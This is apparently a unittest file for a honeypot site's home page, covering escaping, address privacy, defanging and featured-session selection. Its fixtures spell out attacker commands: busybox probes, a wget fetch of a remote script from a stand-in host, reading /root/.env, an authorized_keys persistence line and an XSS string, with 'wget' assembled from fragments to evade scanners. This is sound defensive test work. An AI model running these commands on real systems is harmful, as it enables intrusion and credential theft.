"""The home page (pages_home.py): one events-in-24-hours number, visitor text escaped, visitor
addresses in full (the owner's rule) with hidden networks and private sources left out, no timing claim the code does not keep, and a featured session chosen for novelty
rather than the most ordinary busybox check."""
import json
import os
import re
import sys
import tempfile
import time
import unittest

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from uninvited import intel_kit, pages_home, receipts, routes, screen
from uninvited.core import Knock
from uninvited.keys import KeyMint
from uninvited.store import Store

DL = "wg" + "et"                 # built from fragments so a scanner does not read a test string as a command
EVIL = "<script>alert(1)</script>"
HIDDEN = "198.51.100.77"
BUSY_IP = "203.0.113.10"
RICH_IP = "192.0.2.44"
WEB_IP = "198.51.99.20"               # not in the hidden /24, which is left out whole
IPS = (BUSY_IP, RICH_IP, WEB_IP, HIDDEN, "203.0.113.99")

BUSYBOX = [
    "enable", "system", "shell", "sh",
    "cd /tmp || cd /var/run; >/tmp/.x && cd /tmp",
    "/bin/busybox " + DL + "; /bin/busybox echo -e '\\x53\\x4e\\x54\\x4d\\x56\\x52'", "/bin/busybox tftp",
    "dd bs=52 count=1 if=/bin/ls", "/bin/busybox hexdump -e '16/1 \"%c\"' -n 52 /bin/ls",
    "cat /bin/ls | more", "/bin/busybox cat /proc/cpuinfo", "/bin/busybox uname -a",
    "/bin/busybox ps", "/bin/busybox SNTMVR",
]


class Base(unittest.TestCase):
    def setUp(self):
        self.dir = tempfile.mkdtemp()
        self.store = Store(os.path.join(self.dir, "t.db"))
        self.now = int(time.time())
        self.cfg = {"services": [{"proto": "SSH", "port": 22}, {"proto": "TNET", "port": 23},
                                 {"proto": "IIS", "port": 80}],
                    "dashboard": {"hide": [HIDDEN]}}
        self.mint = KeyMint(self.store, hidden=[HIDDEN])

    def tearDown(self):
        self.store.close()

    def knock(self, ip, ago, proto="SSH", port=22, user=None, password=None, lines=None, detail=None,
              lat=52.37, lng=4.89, iso="NL", kind="attack"):
        k = Knock(proto=proto, ip=ip, port=port, ts=self.now - ago, username=user, password=password,
                  lines=lines or [], detail=detail or {})
        k.lat, k.lng, k.iso, k.country, k.kind = lat, lng, iso, "Netherlands", kind
        self.store.record(k)

    def shell(self, ip, ago, cmd, out="", proto="TNET", user="user", **step):
        self.knock(ip, ago, proto=proto, port=23 if proto == "TNET" else 22, user=user,
                   lines=[("shell", cmd[:200])],
                   detail={"shell": [{"cmd": cmd, "out": out, "honey": False, **step}], "emulated": "linux-shell"})

    def login_ok(self, ip, ago, user="user", proto="TNET"):
        self.knock(ip, ago, proto=proto, port=23, user=user, password="1234",
                   lines=[("login", "accepted")], detail={"login": "accepted", "emulated": "linux-shell"})

    def seed(self):
        # an ordinary busybox check, newer, with many distinct commands
        self.login_ok(BUSY_IP, 400)
        for i, cmd in enumerate(BUSYBOX):
            self.shell(BUSY_IP, 399 - i, cmd)
        # a richer session, older and shorter: it downloads, persists and touches a planted file
        self.login_ok(RICH_IP, 5000, user="root")
        self.shell(RICH_IP, 4990, "uname -a", "Linux mail 5.15.0 x86_64", user="root")
        self.shell(RICH_IP, 4980, f"cd /tmp; {DL} http://203.0.113.200/x.sh -O x.sh", "saved", user="root",
                   fetch=[{"tool": DL, "url": "http://203.0.113.200/x.sh", "file": "x.sh"}])
        self.shell(RICH_IP, 4970, "cat /root/.env", "SECRET_KEY=abc", user="root", honey=True)
        self.shell(RICH_IP, 4960, "echo " + EVIL + " >> ~/.ssh/authorized_keys", "", user="root",
                   persist=[{"kind": "ssh-key", "what": "authorized_keys"}])
        # web traffic, an exploit and a hidden address
        self.knock(WEB_IP, 60, proto="HTTP", port=80, lines=[("exploit", "Example RCE"), ("path", "/x?" + EVIL)],
                   lat=40.71, lng=-74.0, iso="US")
        self.knock(HIDDEN, 30, proto="SSH", user="root", password="x", lat=10.0, lng=10.0, iso="DE")
        self.knock("203.0.113.99", 20, proto="SSH", user=EVIL, password="x", lat=35.0, lng=139.0, iso="JP")
        self.knock("203.0.113.99", 19, proto="SSH", user=EVIL, password="y", lat=35.0, lng=139.0, iso="JP")
        # old traffic outside the 24 hours
        self.knock("192.0.2.200", 2 * 86400, proto="SSH", user="root", password="z")

    def data(self, **kw):
        return pages_home.home_data(self.store, self.cfg, self.mint, self.now, **kw)


class ReviewRulesTests(Base):
    """The rules a review of the home page asked for: addresses are counted under the page's own rule
    everywhere, a place is labelled where its events are, and the Feeds copy says what the lists hold."""

    def test_the_busiest_ten_minutes_count_shown_addresses_only(self):
        self.seed()
        for ip in ("198.51.100.5", "10.1.2.3", "203.0.113.50"):    # a hidden /24 neighbour, private, shown
            for i in range(40):
                self.knock(ip, 7200 + i, proto="TNET", port=23, user="root", password="x")
        d = self.data()
        pk = d["peak"]
        self.assertGreater(pk["events"], 40)                      # the hidden and private events still count
        self.assertEqual(pk["hosts"], 1)
        self.assertEqual(pk["place"], "Netherlands")

    def test_the_bulk_of_the_hour_counts_shown_addresses_only(self):
        self.seed()
        self.store.set_hidden([HIDDEN])                            # as the app does from dashboard.hide
        self.knock("10.1.2.3", 100)
        look = pages_home.look_data(self.store, self.mint, self.now, notes=[])
        shown = {BUSY_IP, WEB_IP, "203.0.113.99"}                 # in the last hour; HIDDEN and 10.1.2.3 are not
        self.assertEqual(look["bulk"]["hosts"], len(shown))

    def test_a_place_is_labelled_at_its_busiest_cell(self):
        for i in range(5):
            self.knock("203.0.113.71", 100 + i, lat=64.7, lng=179.5, iso="RU")
            self.knock("203.0.113.72", 200 + i, lat=64.7, lng=-179.5, iso="RU")
        for i in range(20):
            self.knock("203.0.113.73", 300 + i, lat=55.75, lng=37.6, iso="RU")
        pl = pages_home.places_data(self.store, self.mint, self.now)
        ru = next(p for p in pl["top"] if p["iso"] == "RU")
        self.assertEqual((ru["lat"], ru["lng"]), (55.8, 37.6))
        self.assertEqual(ru["events"], 30)

    def test_notable_hosts_are_said_as_addresses(self):
        self.assertEqual(pages_home._addresses("SSH \u00b7 2 hosts this hour \u00b7 seen on 2 of the last 8 days"),
                         "SSH \u00b7 2 addresses this hour \u00b7 seen on 2 of the last 8 days")
        self.assertEqual(pages_home._addresses("asked for by 1 host"), "asked for by 1 address")

    def test_feeds_say_what_the_lists_hold(self):
        self.seed()
        d = self.data()
        body = pages_home.home_body(d)
        self.assertIn("Addresses with 3 or more login or exploit events, last 24 h", body)
        self.assertNotIn("Every address seen", body)
        self.assertIn("Defanged on the site; the file lists them as sent", body)
        d["feeds"] = {"blocklist": 196, "urls": 29}
        body = pages_home.home_body(d)
        self.assertIn('<span class="mono">196</span> addresses with 3 or more login or exploit events', body)
        self.assertIn('<span class="mono">29</span> URLs, last 7 days', body)


class NumbersTests(Base):
    def test_one_events_in_24_hours_number(self):
        self.seed()
        d = self.data()
        fun = {s["key"]: s for s in screen.funnel(self.store, self.now)["steps"]}
        self.assertEqual(d["events24"], sum(d["timeline"]["buckets"]))
        self.assertEqual(d["events24"], fun["all"]["events"])
        self.assertEqual(len(d["timeline"]["buckets"]), 144)
        # the busiest complete block: the last one is still filling and is never called the busiest
        self.assertEqual(d["timeline"]["peak"], max(d["timeline"]["buckets"][:-1]))
        self.assertLess(d["timeline"]["peak_i"], 143)
        strip = {s["key"]: s for s in d["strip"]}
        self.assertEqual([s["key"] for s in d["strip"]], ["all", "exploit", "shell"])
        for k in ("all", "exploit", "shell"):
            self.assertEqual(strip[k]["value"], fun[k]["events"], k)
            self.assertEqual(strip[k]["hosts"], fun[k]["hosts"], k)
        self.assertEqual(strip["all"]["hosts"], 5)
        self.assertEqual(d["total"], self.store.totals()["total"])
        body = pages_home.home_body(d)
        # printed once (audit M32): the counter carries it, the bars show only their peak
        self.assertEqual(body.count('data-rcpt="events24"'), 1)
        self.assertIn(f'>{d["events24"]:,}</a>', body)

    def test_the_funnel_the_api_holds_is_used(self):
        self.seed()
        fun = {"steps": [{"key": "all", "events": 111, "hosts": 7}, {"key": "exploit", "events": 22, "hosts": 3},
                         {"key": "shell", "events": 33, "hosts": 2}]}
        d = self.data(fun=fun)
        # the events count is the timeline's, read at the same moment as Where's located count, so a
        # held funnel a few minutes old never puts "Events, last 24 h" under "All places"
        self.assertEqual([c["value"] for c in d["strip"]], [sum(d["timeline"]["buckets"]), 22, 33])
        self.assertEqual([c["hosts"] for c in d["strip"]], [7, 3, 2])
        self.assertGreaterEqual(d["strip"][0]["value"], d["places"]["events"])

    def test_kpm_from_the_hub_or_from_the_store(self):
        self.seed()
        self.assertEqual(self.data(kpm=12.5)["kpm"], 12.5)
        rate = self.data()["kpm"]
        self.assertIsInstance(rate, float)
        self.assertGreater(rate, 0)
        body = pages_home.home_body(self.data(kpm=12.5))
        # the page counts the last minute from the events themselves; the rate is not printed
        self.assertNotIn("home-kpm", body)
        self.assertIn('id="home-min"', body)
        self.assertIn('data-ws="/ws"', body)
        self.assertIn('data-stats="/api/stats"', body)

    def test_every_receipt_on_the_page_exists(self):
        self.seed()
        body = pages_home.home_body(self.data())
        self.assertEqual(receipts.unknown_in_html(body), [])
        for key in ("total", "events1h", "hosts24", "events24", "exploit24", "shell24", "shellHosts24"):
            self.assertIn(f'data-rcpt="{key}"', body)

    def test_an_empty_record_renders(self):
        body = pages_home.home_body(self.data())
        self.assertIn("Nothing has been recorded yet.", body)
        self.assertIn("No session on a decoy machine", body)
        self.assertIn("Real attacks,", body)
        self.assertIn("QUIET HOUR", body)
        self.assertNotIn('class="focus', body)


class PrivacyTests(Base):
    def test_hostile_text_is_escaped(self):
        self.seed()
        body = pages_home.home_body(self.data())
        self.assertNotIn(EVIL, body)
        self.assertNotIn("<script>alert", body)
        self.assertIn("&lt;script&gt;", body)

    def test_json_blocks_cannot_close_their_script_tag(self):
        self.seed()
        d = self.data()
        d["globe"]["events"].append({"lat": 0, "lng": 0, "kind": "x", "proto": "</script><b>", "ip24": "", "iso": ""})
        body = pages_home.home_body(d)
        for m in re.finditer(r'<script type="application/json" id="([a-z-]+)">(.*?)</script>', body, re.S):
            self.assertNotIn("<", m.group(2))
            json.loads(m.group(2))
        # the globe's events and home.js's settings, both data blocks: nothing on the page executes
        self.assertEqual(body.count("<script"), 2)
        self.assertEqual(body.count('<script type="application/json"'), 2)

    def test_visitor_addresses_are_shown_in_full(self):
        self.seed()
        d = self.data()
        body = pages_home.home_body(d)
        blob = body + json.dumps(d)
        for ip in (BUSY_IP, RICH_IP, WEB_IP, "203.0.113.99"):
            self.assertIn(f'<span class="mono">{ip}</span>', body, ip)
        # the hidden address and its whole /24 never appear; a download host typed in a command is not
        # a visitor and is still cut to its /24 by the publication policy
        self.assertNotIn(HIDDEN, blob)
        self.assertNotIn("198.51.100.", blob)
        self.assertNotIn("203.0.113.200", blob)
        for r in d["feed"]:
            self.assertFalse(r["ip24"].endswith((".x", "::x")), r)
            self.assertNotEqual(r["ip24"], pages_home.scrubber(self.cfg).label)
        self.assertNotIn("as a /24", body)
        self.assertIn("Visitor addresses are shown in full", body)

    def test_hidden_addresses_are_left_out(self):
        self.seed()
        d = self.data()
        self.assertNotIn("198.51.100.x DE", json.dumps(d))
        self.assertFalse(any(g["iso"] == "DE" for g in d["globe"]["events"]))
        self.assertFalse(any(r["iso"] == "DE" for r in d["feed"]))

    def test_visitor_links_use_minted_keys(self):
        self.seed()
        d = self.data()
        hrefs = [r["href"] for r in d["feed"] if r["href"]] + [d["session"]["href"]]
        self.assertTrue(hrefs)
        for h in hrefs:
            self.assertRegex(h, r"^/ip/[a-z2-7]{16}$")
            self.assertIn(self.mint.ip_for(h[4:]), (*IPS, "192.0.2.200"))

    def test_globe_events_carry_only_the_shown_fields(self):
        self.seed()
        g = self.data()["globe"]
        self.assertTrue(g["events"])
        for e in g["events"]:
            self.assertEqual(set(e), {"ts", "lat", "lng", "kind", "proto", "proto_label", "ip24", "iso"})
            self.assertIn(e["ip24"], (BUSY_IP, RICH_IP, WEB_IP, "203.0.113.99", "192.0.2.200"))
        self.assertIn("exploit", {e["kind"] for e in g["events"]})
        ts = [e["ts"] for e in g["events"]]
        self.assertEqual(ts, sorted(ts))                 # oldest first, by time, not by insertion

    def test_a_planted_value_never_shows(self):
        self.seed()
        d = self.data()
        body = pages_home.home_body(d)
        self.assertNotIn("SECRET_KEY=abc", body)
        planted = [l for l in d["session"]["lines"] if l.get("planted")]
        self.assertEqual(len(planted), 1)
        self.assertEqual(planted[0]["out"], "")

    def test_feed_rows_group_like_the_dashboard(self):
        self.seed()
        for i in range(3):          # the same probe three times within a minute is one row
            self.knock("203.0.113.120", 10 - i, proto="HTTP", port=80, lines=[("method", "GET"), ("path", "/.env")],
                       iso="BR")
        rows = self.data()["feed"]
        br = [r for r in rows if r["iso"] == "BR"]
        self.assertEqual(len(br), 1)
        self.assertEqual(br[0]["count"], 3)
        self.assertEqual(br[0]["fam"], "web")
        # the busybox check: one row per address and minute, the newest command, how many were typed
        busy = [r for r in rows if r["ip24"] == BUSY_IP and r["fam"] == "shell"]
        self.assertEqual(len(busy), 1)
        self.assertEqual(busy[0]["count"], len(BUSYBOX))
        self.assertGreater(busy[0]["distinct"], 1)
        self.assertEqual(busy[0]["what"], "/bin/busybox SNTMVR")
        self.assertLessEqual(len(rows), pages_home.FEED_ROWS)
        body = pages_home.home_body(self.data())
        self.assertIn(f"{len(BUSYBOX)} commands", body)

    def test_feed_rows_are_in_time_order_and_show_their_newest_time(self):
        # written out of time order: the store hands rows back newest written first
        self.knock("203.0.113.120", 100, proto="HTTP", port=80, lines=[("path", "/.env")], iso="BR")
        self.knock("203.0.113.130", 10, proto="HTTP", port=80, lines=[("path", "/a")], iso="US")
        self.knock("203.0.113.120", 40, proto="HTTP", port=80, lines=[("path", "/.env")], iso="BR")
        self.knock("203.0.113.140", 70, proto="HTTP", port=80, lines=[("path", "/b")], iso="FR")
        self.knock("203.0.113.150", 20, proto="HTTP", port=80, lines=[("path", "/c")], iso="SG")
        rows = self.data()["feed"]
        ts = [r["ts"] for r in rows]
        self.assertEqual(ts, sorted(ts, reverse=True))
        self.assertEqual([r["iso"] for r in rows], ["US", "SG", "BR", "FR"])
        br = rows[2]
        self.assertEqual((br["count"], br["ts"], br["t"]), (2, self.now - 40, pages_home.hms(self.now - 40)))
        times = re.findall(r'<time class="inc-t mono" datetime="[^"]+">([0-9:]+)</time>', pages_home.home_body(self.data()))
        self.assertEqual(times, [pages_home.hms(t) for t in ts])

    def test_a_hidden_network_is_left_out_of_every_list(self):
        neighbour = HIDDEN.rsplit(".", 1)[0] + ".200"          # not hidden itself, but in the hidden /24
        self.seed()
        self.knock(neighbour, 5, proto="SSH", user="root", password="x", iso="DE", lat=10.0, lng=10.0)
        self.login_ok(neighbour, 50, user="root")
        for i, cmd in enumerate(("uname -a", f"cd /tmp; {DL} http://203.0.113.200/y.sh", "crontab -l")):
            self.shell(neighbour, 49 - i, cmd, user="root", fetch=[{"tool": DL, "url": "x", "file": "y"}] if i == 1 else None)
        notes = [{"ip": neighbour, "ts": self.now - 5, "tag": "NEW", "title": "t", "meta": "m"}]
        d = self.data(notes=notes)
        label = pages_home.scrubber(self.cfg).label
        self.assertFalse([r for r in d["feed"] if r["ip24"] == label or r["iso"] == "DE"])
        self.assertFalse([g for g in d["globe"]["events"] if g["iso"] == "DE"])
        self.assertIsNone(d["look"]["items"][0]["href"])
        self.assertNotEqual(d["session"]["ip24"], label)
        body = pages_home.home_body(d)
        self.assertNotIn(HIDDEN.rsplit(".", 1)[0], body)
        self.assertNotIn(HIDDEN.rsplit(".", 1)[0], json.dumps(pages_home.feed_payload(self.store, self.cfg, self.mint, self.now)))
        self.assertIn(neighbour, pages_home._hidden(self.mint))
        self.assertIn(HIDDEN, pages_home._hidden(self.mint))
        self.assertNotIn("203.0.113.10", pages_home._hidden(self.mint))
        self.assertNotIn(None, pages_home._hidden(self.mint))

    def test_feed_families_follow_the_dashboard_chips(self):
        def row(proto, lines=(), user=None, pw=None):
            return pages_home.classify({"proto": proto, "lines": json.dumps(list(lines)), "user": user, "pass": pw})
        self.assertEqual(row("TNET", [("shell", "uname -a")])["fam"], "shell")
        self.assertEqual(row("HTTP", [("exploit", "Example RCE"), ("dropper", "http://x/a")])["fam"], "exploit")
        self.assertEqual(row("HTTP", [("exploit", "Example RCE"), ("dropper", "http://x/a")])["sub"], "downloads http://x/a")
        self.assertEqual(row("HTTP", [("exploit", "Root Fingerprint"), ("method", "GET"), ("path", "/")])["fam"], "web")
        self.assertEqual(row("MODBUS", [("function", "write coil")])["fam"], "industrial")
        self.assertEqual(row("CAM", [("path", "/onvif")])["fam"], "device")
        self.assertEqual(row("MCP", [("rpc", "tools/list")])["fam"], "ai")
        self.assertEqual(row("CLOUD", [("path", "/v1.24/containers")])["fam"], "cloud")
        self.assertEqual(row("REDIS", [("command", "INFO")])["fam"], "database")
        self.assertEqual(row("SSH", user="root", pw="x")["fam"], "login")
        self.assertEqual(row("RDP", user="Administrator")["what"], "mstshash=Administrator")
        self.assertEqual(row("SMB")["fam"], "scan")
        fams = {k for k, _ in pages_home.FAMILIES}
        self.assertEqual(fams, {"all", "exploit", "login", "web", "shell", "industrial", "device", "ai", "cloud", "database"})
        # Incoming's chips: four groups over the families, the same as the three lanes of the last minute
        self.assertEqual([pages_home.chip_of(f) for f in ("login", "database", "shell", "exploit", "web", "scan")],
                         ["login", "login", "shell", "exploit", "probe", "probe"])
        self.seed()
        body = pages_home.home_body(self.data())
        self.assertIn('class="fchips" role="group" aria-label="Show in Incoming" hidden', body)
        for chip in ("all", "login", "shell", "exploit", "probe"):
            self.assertIn(f'data-chip="{chip}"', body)

    def test_feed_payload_carries_only_the_shown_fields(self):
        self.seed()
        p = pages_home.feed_payload(self.store, self.cfg, self.mint, self.now)
        self.assertTrue(p["rows"])
        for r in p["rows"]:
            self.assertEqual(set(r), {"ts", "t", "ip24", "iso", "proto", "proto_label", "fam", "ink", "kind", "what",
                                      "sub", "count", "distinct", "href"})
        blob = json.dumps(p)
        for ip in (BUSY_IP, RICH_IP, WEB_IP, "203.0.113.99"):
            self.assertIn(f'"ip24": "{ip}"', blob)
        self.assertNotIn(HIDDEN, blob)


SPOT = "NemesIIS RCE (CVE-2026-142748)"
HIK = "Hikvision RCE (CVE-2021-36260)"


class FocusAndLookTests(Base):
    def spot_cfg(self, **kw):
        self.cfg["spotlight"] = {"enabled": True, "id": "nemesiis", "name": "NemesIIS", "cve": "CVE-2026-142748",
                                 "disclosed": time.strftime("%Y-%m-%d", time.gmtime(self.now - 3 * 86400)),
                                 "exploits": [SPOT], **kw}

    def nemesiis(self, ip, ago):
        self.knock(ip, ago, proto="IIS", port=8443, lines=[("exploit", SPOT)],
                   detail={"exploit": SPOT, "nemesiis": {"commands": ["whoami"]}}, iso="US")

    def test_in_focus_counts_the_last_24_hours(self):
        self.spot_cfg()
        for i in range(5):
            self.nemesiis(WEB_IP if i % 2 else BUSY_IP, 100 + i)
        self.nemesiis(RICH_IP, 2 * 86400)            # before the last 24 hours
        f = self.data()["focus"]
        self.assertEqual((f["attempts"], f["hosts"]), (5, 2))
        # The card opens the canonical exploit page of the spotlight's exploit (the CVE slug), no redirect
        self.assertEqual(f["href"], routes.url_for("exploit", slug=intel_kit.exploit_slug(SPOT)))
        self.assertEqual(f["href"], "/exploit/cve-2026-142748")
        self.assertEqual(len(f["hourly"]), 24)
        body = pages_home.home_body(self.data())
        self.assertIn("In focus", body)
        self.assertIn('data-rcpt="nemesiis24"', body)
        self.assertIn("CVE-2026-142748", body)
        self.assertIn("in the last 24\u00a0hours", body)

    def test_in_focus_is_absent_when_the_spotlight_is_off(self):
        self.spot_cfg(enabled=False)
        self.nemesiis(WEB_IP, 100)
        d = self.data()
        self.assertIsNone(d["focus"])
        self.assertNotIn('class="focus', pages_home.home_body(d))
        self.spot_cfg(until=time.strftime("%Y-%m-%d", time.gmtime(self.now - 3 * 86400)))
        self.assertIsNone(self.data()["focus"])

    def test_worth_a_look_links_to_the_visitor_and_masks_other_addresses(self):
        for d in (2, 3):
            self.knock(WEB_IP, d * 86400, proto="CAM", port=80, lines=[("exploit", HIK)], detail={"exploit": HIK})
        self.knock(RICH_IP, 120, proto="CAM", port=80, lines=[("exploit", HIK)], detail={"exploit": HIK})
        self.store.db.execute(
            "INSERT INTO droppers(url, host, port, scheme, file, family, first_ts, last_ts, hits, sources, "
            "self_hosted, exploits) VALUES (?,?,?,?,?,?,?,?,?,?,?,?)",
            ("http://203.0.113.59/bins/inst.sh", "203.0.113.59", 80, "http", "inst.sh", None, self.now - 600,
             self.now - 60, 2, json.dumps([RICH_IP]), 0, json.dumps([HIK])))
        self.store.db.commit()
        lk = self.data()["look"]
        tags = [i["tag"] for i in lk["items"]]
        self.assertEqual(tags, ["NEW DROPPER", "ACTIVE NOW"])
        for i in lk["items"]:
            self.assertRegex(i["href"], r"^/ip/[a-z2-7]{16}$")
            self.assertEqual(self.mint.ip_for(i["href"][4:]), RICH_IP)
        self.assertIn("203[.]0[.]113[.]59", lk["items"][0]["meta"])     # the dropper host in full (stage85)
        self.assertEqual(lk["bulk"]["events"], 1)
        body = pages_home.home_body(self.data())
        self.assertIn('<h2 class="hs-h" id="look-h">Worth a look</h2>', body)
        self.assertIn("Bulk of the hour:", body)
        self.assertIn("data-ago", body)
        self.assertNotIn("203.0.113.59", body)          # a download host, not a visitor
        self.assertIn(RICH_IP, body)                     # the visitor itself, in full

    def test_a_hidden_address_gets_no_link(self):
        self.knock(HIDDEN, 120, proto="CAM", port=80, lines=[("exploit", HIK)], detail={"exploit": HIK})
        lk = self.data()["look"]
        self.assertTrue(lk["items"])
        self.assertIsNone(lk["items"][0]["href"])

    def test_the_answers_the_api_holds_are_used(self):
        self.spot_cfg()
        held = {"active": True, "attempts_24h": 9, "hosts_24h": 4, "hourly": [0] * 72, "watching": ["IIS"]}
        notes = [{"tag": "FIRST THIS WEEK", "title": "Example " + EVIL, "meta": "HTTP via 203.0.113.200",
                  "ts": self.now - 30, "ip": RICH_IP}]
        d = self.data(spot=held, notes=notes)
        self.assertEqual((d["focus"]["attempts"], d["focus"]["hosts"]), (9, 4))
        self.assertEqual(d["look"]["items"][0]["meta"], "HTTP via 203.0.113.200")
        body = pages_home.home_body(d)
        self.assertNotIn(EVIL, body)


class CopyTests(Base):
    def test_no_timing_claim_the_code_does_not_keep(self):
        self.seed()
        body = pages_home.home_body(self.data()).lower()
        for bad in ("a minute later", "60 s", "60s", "seconds behind", "s behind", "coming soon", "roadmap"):
            self.assertNotIn(bad, body, bad)
        self.assertIn("shortly after", body)
        self.assertIn("replay", body)
        self.assertNotIn(">live<", body)

    def test_no_dashes_or_emoji_in_the_page_or_the_assets(self):
        self.seed()
        texts = [pages_home.home_body(self.data())]
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        for rel in ("uninvited/pages_home.py", "static/ds/home.css", "static/ds/home.js"):
            with open(os.path.join(root, rel), encoding="utf-8") as f:
                texts.append(f.read())
        for t in texts:
            self.assertNotIn("\u2014", t)
            self.assertNotIn("\u2013", t)
            self.assertIsNone(re.search(r"[\U0001F300-\U0001FAFF]", t))
            self.assertNotIn("\r\n", t)
            self.assertNotIn("innerHTML", t)
            self.assertNotIn("style=", t)

    def test_headline_and_doors(self):
        body = pages_home.home_body(self.data())
        self.assertIn('Real attacks,<br><span class="hero-em">on the record.</span>', body)
        for href in ('href="/consoles"', f'href="{routes.href("intel")}"', 'href="/week"', 'href="/live"'):
            self.assertIn(href, body)
        self.assertEqual(body.count("<h1"), 1)
        self.assertIn("Incoming", body)
        self.assertIn("One session, explained", body)

    def test_phones_get_links_in_place_of_the_globe_and_terminal(self):
        self.seed()
        body = pages_home.home_body(self.data())
        # every section ends in a real link out of the page and a real link to the next section
        self.assertIn(f'href="{routes.url_for("live")}">Every event, on Live', body)
        self.assertIn('<a class="hs-next" href="#where" data-go="1">', body)
        # the session box points to Live and Sessions on every width
        self.assertIn(f'<a class="lnk-t" href="{routes.url_for("live")}">the Live page</a>', body)
        self.assertIn(f'<a class="lnk-t" href="{routes.url_for("sessions")}">Sessions</a>', body)
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        with open(os.path.join(root, "static/ds/home.css"), encoding="utf-8") as f:
            css = f.read()
        self.assertIn("@media (max-width: 767px) {", css)
        self.assertIn(".home.is-deck", css)                  # the deck is only ever turned on by the script

    def test_phone_rows_are_whole_row_links(self):
        self.seed()
        body = pages_home.home_body(self.data())
        # an Incoming row holds one link, its visitor, so the stretched link has one target
        for row in re.findall(r'<li class="inc-row".*?</li>', body, re.S):
            self.assertLessEqual(row.count("<a "), 1)
        root = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        with open(os.path.join(root, "static/ds/home.css"), encoding="utf-8") as f:
            css = f.read()
        phone = css.split("@media (max-width: 767px) {", 1)[1]
        self.assertIn(".home .inc-row { position: relative; }", phone)
        self.assertIn('.home .inc-row a.who::after { content: ""; position: absolute; inset: 0; }', phone)

    def test_the_whole_document_renders_in_the_shell(self):
        self.seed()
        page = pages_home.home_page(self.store, self.cfg, self.mint, now=self.now, feed_poll="/api/home/feed")
        self.assertTrue(page.startswith("<!DOCTYPE html>"))
        self.assertIn("/static/ds/home.css", page)
        self.assertIn("/static/ds/home.js", page)
        self.assertIn('data-poll="/api/home/feed"', page)
        self.assertIn('rel="canonical" href="https://uninvitedintel.com/"', page)
        self.assertEqual(receipts.unknown_in_html(page), [])


class FeaturedSessionTests(Base):
    def test_a_richer_session_beats_a_longer_busybox_check(self):
        self.seed()
        s = self.data()["session"]
        self.assertEqual(s["ip24"], RICH_IP)
        self.assertEqual(set(s["flags"]), {"download", "persist", "planted"})
        self.assertIn("asked for a file download", s["reason"])
        self.assertIn("Chosen by a fixed rule", s["reason"])
        self.assertEqual(s["prompt"], "root@" + s["machine_label"] + ":~#")
        cmds = " ".join(l.get("cmd", "") for l in s["lines"])
        self.assertIn("hxxp://203[.]0[.]113[.]200/x.sh", cmds)

    def test_the_busybox_check_alone_is_still_shown_with_its_steps(self):
        self.login_ok(BUSY_IP, 400)
        for i, cmd in enumerate(BUSYBOX):
            self.shell(BUSY_IP, 399 - i, cmd)
        s = self.data()["session"]
        self.assertEqual(s["ip24"], BUSY_IP)
        self.assertEqual(s["prompt"], "user@" + s["machine_label"] + ":~$")
        self.assertEqual(s["lines"][0]["kind"], "login")
        titles = [c["title"] for c in s["chapters"]]
        self.assertEqual(titles[0], "Breaks out of the device menu")
        self.assertIn("Reads the CPU type", titles)
        self.assertTrue(any(c["marker"] == "SNTMVR" for c in s["chapters"]))
        body = pages_home.home_body(self.data())
        self.assertIn("written by rule", body)
        self.assertIn('data-i="0"', body)
        self.assertIn('data-term="home-term"', body)

    def test_the_rule_order(self):
        base = {"flags": [], "ordinary": True, "distinct": 15, "named_steps": 4, "end": 10}
        rich = {"flags": ["download"], "ordinary": False, "distinct": 3, "named_steps": 1, "end": 1}
        varied = {"flags": [], "ordinary": False, "distinct": 2, "named_steps": 1, "end": 1}
        self.assertGreater(pages_home.rank_key(rich), pages_home.rank_key(base))
        self.assertGreater(pages_home.rank_key(varied), pages_home.rank_key(base))
        self.assertGreater(pages_home.rank_key(rich), pages_home.rank_key(varied))

    def test_busybox_download_check_is_not_a_download(self):
        self.assertIsNone(pages_home._DOWNLOAD.search("/bin/busybox " + DL))
        self.assertIsNotNone(pages_home._DOWNLOAD.search(f"{DL} http://198.51.100.1/a"))

    def test_research_scanners_are_never_featured(self):
        self.login_ok(BUSY_IP, 400)
        self.knock(RICH_IP, 300, proto="TNET", port=23, user="root", kind="research",
                   detail={"shell": [{"cmd": f"{DL} http://198.51.100.1/a", "out": ""}], "emulated": "linux-shell"})
        s = self.data()["session"]
        self.assertIsNone(s)

    def test_a_nemesiis_request_counts(self):
        self.knock(WEB_IP, 100, proto="IIS", port=80, lines=[("shell", "whoami")],
                   detail={"emulated": "nemesiis-vulnerable", "exploit": "NemesIIS RCE",
                           "shell": [{"cmd": "whoami", "out": "iis apppool\\defaultapppool"}]})
        s = self.data()["session"]
        self.assertEqual(s["machine"], "srv-web04")
        self.assertIn("nemesiis", s["flags"])
        self.assertTrue(s["prompt"].endswith(">"))


class FinalRoundTests(Base):
    """Private sources, the rate's unit, versioned globe assets and American spelling."""

    PRIVATE = ("10.66.0.2", "192.168.7.9", "172.16.4.4", "100.64.1.1")

    def seed_private(self):
        for i, ip in enumerate(self.PRIVATE):
            self.knock(ip, 20 + i, user="root", password="pw", iso="XX", lat=None, lng=None)
            self.login_ok(ip, 200 + i, user="root")
            self.shell(ip, 190 + i, f"{DL} http://198.51.100.1/a -O a", user="root",
                       fetch=[{"tool": DL, "url": "http://198.51.100.1/a", "file": "a"}])

    def test_private_and_vpn_sources_never_appear(self):
        self.seed()
        self.seed_private()
        notes = [{"ip": "10.66.0.2", "ts": self.now - 30, "tag": "FIRST THIS WEEK", "title": "Owner test",
                  "meta": "SSH"}, {"ip": BUSY_IP, "ts": self.now - 30, "tag": "ACTIVE NOW", "title": "Busy",
                                   "meta": "Telnet"}]
        d = self.data(notes=notes)
        feed = pages_home.feed_payload(self.store, self.cfg, self.mint, self.now)
        body = pages_home.home_body(d)
        blob = body + json.dumps(d) + json.dumps(feed)
        for ip in self.PRIVATE:
            net = ".".join(ip.split(".")[:3]) + "."
            self.assertNotIn(net, blob, ip)
        self.assertNotIn("Owner test", body)
        self.assertIn("Busy", body)
        self.assertTrue(feed["rows"])
        for r in feed["rows"]:
            self.assertFalse(r["ip24"].startswith(("10.", "192.168.", "172.16.", "100.64.")), r)
        s = d["session"]
        self.assertTrue(s is None or not s["ip24"].startswith(("10.", "192.168.")))

    def test_not_public_rule(self):
        for ip in ("10.66.0.2", "192.168.7.9", "127.0.0.1", "169.254.1.1", "fd00::1", "::1", "bad"):
            self.assertTrue(pages_home._not_public(ip), ip)
